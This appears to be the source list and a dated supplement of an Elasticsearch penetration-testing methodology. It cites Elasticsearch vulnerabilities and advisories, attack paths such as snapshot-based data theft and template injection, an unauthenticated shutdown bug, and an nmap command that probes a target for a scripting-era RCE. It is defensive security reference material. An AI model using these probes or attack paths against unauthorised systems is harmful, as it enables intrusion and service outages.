Verification trail for this methodology — URLs actually consulted. Elastic ships parallel fix lines; confirm the exact build against the linked advisory before reporting.

- Elastic `_cat` API reference — https://www.elastic.co/docs/api/doc/elasticsearch/group/endpoint-cat
- Elastic "Security for Elasticsearch is now free" (TLS/RBAC/realms at Basic tier, 6.8.0/7.1.0) — https://www.elastic.co/blog/security-for-elasticsearch-is-now-free
- Elastic reindex API reference (`source.remote.host`, `reindex.remote.whitelist` node setting) — https://www.elastic.co/docs/api/doc/elasticsearch/operation/operation-reindex
- Elastic restore-snapshot docs (restore can overwrite system auth indices) — https://www.elastic.co/docs/deploy-manage/tools/snapshot-and-restore/restore-snapshot
- elastic/elasticsearch#34454 — "snapshot is effectively a read" (register repo + restore on a cluster you control) — https://github.com/elastic/elasticsearch/issues/34454
- SecureFlag, "Stretching the Elasticsearch" (Mustache `{{{triple-brace}}}` search-template injection, stored `_scripts` templates) — https://blog.secureflag.com/2020/08/19/stretching-the-elasticsearch/
- NVD, CVE-2014-3120 (default dynamic scripting RCE, pre-1.2; KEV) — https://nvd.nist.gov/vuln/detail/CVE-2014-3120
- NVD, CVE-2015-1427 (Groovy sandbox escape, pre-1.3.8/1.4.3; KEV) — https://nvd.nist.gov/vuln/detail/CVE-2015-1427
- Elastic ESA-2025-14 / CVE-2025-54988 (ingest-attachment Tika XXE) — https://discuss.elastic.co/c/announcements/security-announcements
- Elastic ESA-2026-114 / CVE-2026-72649 (ML trained-model deserialization → code execution, `manage_ml`) — https://discuss.elastic.co/c/announcements/security-announcements
- Elastic ESA-2025-g9cq-g926 / CVE-2025-15710 (malicious model → node file read, `manage_ml`) — https://discuss.elastic.co/t/elasticsearch-8-17-7-8-18-2-9-0-2-security-update-esa-2025-g9cq-g926/392135
- Elastic ESA-2026-143 / CVE-2026-78607 (custom-inference credential exposure) — https://discuss.elastic.co/t/elasticsearch-8-19-19-9-3-8-9-4-4-9-5-1-security-update-esa-2026-143/390094
- Elastic ESA-2026-197 / CVE-2026-103007 (`manage_roles` self-escalation) and ESA-2026-199 / CVE-2026-103009 (cross-cluster API-key scope gap) — https://discuss.elastic.co/c/announcements/security-announcements
- CVE-2026-141150 (PIT cross-index read / IDOR) — https://nvd.nist.gov/vuln/detail/CVE-2026-141150
- Elastic ESA-2025-18 / CVE-2025-37727 (reindex audit-log body disclosure) — https://discuss.elastic.co/t/elasticsearch-8-18-8-8-19-5-9-0-8-9-1-5-security-update-esa-2025-18/382453
- Elastic ESA-2025-33 / CVE-2025-68384 and ESA-2025-2pr4-hqwm / CVE-2025-15709 (ES\|QL / settings DoS) — https://discuss.elastic.co/c/announcements/security-announcements
- NVD, CVE-2024-52979 (Mustache search-template DoS, <7.17.25 / <8.16.0) — https://nvd.nist.gov/vuln/detail/CVE-2024-52979
- Adminer `elastic` driver SSRF context, CVE-2021-21311 — https://nvd.nist.gov/vuln/detail/CVE-2021-21311

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Source: aw-junaid/bug-bounty ELK Stack methodology + Elasticsearch cheatsheet, rewritten (MIT; accessed 2026-12-15; facts verified against GHSA records). Diff verdict: nearly everything the source carries for Elasticsearch — unauth data-plane enumeration (`_cat`, `_search`), the auth fork, built-in users, the CVE-2014-3120 / CVE-2015-1427 era table, credential sources — maps to Phases 1–5 and the quick table; skipped as covered. Surviving deltas: one verified DoS CVE the quick table lacks, and one tooling row. The source's hydra credential-brute-force suggestion is refused outright (this page's noise discipline forbids spraying); its stored-groovy-script persistence variant and legacy `/_shutdown` endpoint claims went unverified and stay out.

- **CVE-2022-23712 (GHSA-wh6w-69xc-5rq5, CVSS 7.5)** — an *unauthenticated* node shutdown, Elasticsearch 8.0.0–8.2.0, fixed 8.2.1: a specifically formatted network request (CWE-754 improper-check class) crashes a node with no credential at all. A DoS row for the quick table under the standing "note, don't fire" discipline: an 8.0–8.2 banner adds a one-request kill primitive to the Phase 5 risk framing — report it version-gated, never demonstrate on production. It also sharpens the era read: the 8.0.x generation is not merely "pre-hardening", it carries its own unauth DoS line.
- **nmap NSE `http-vuln-cve2015-1427`** — verified present in the nmap script repository; one command (`nmap --script=http-vuln-cve2015-1427 -p 9200 <target>`) both fingerprints and tests the scripting-era banner of Phase 5 without hand-rolling a `script_fields` payload — consistent with this page's "use published PoCs" discipline for the DESTRUCTIVE scripting-era bugs.
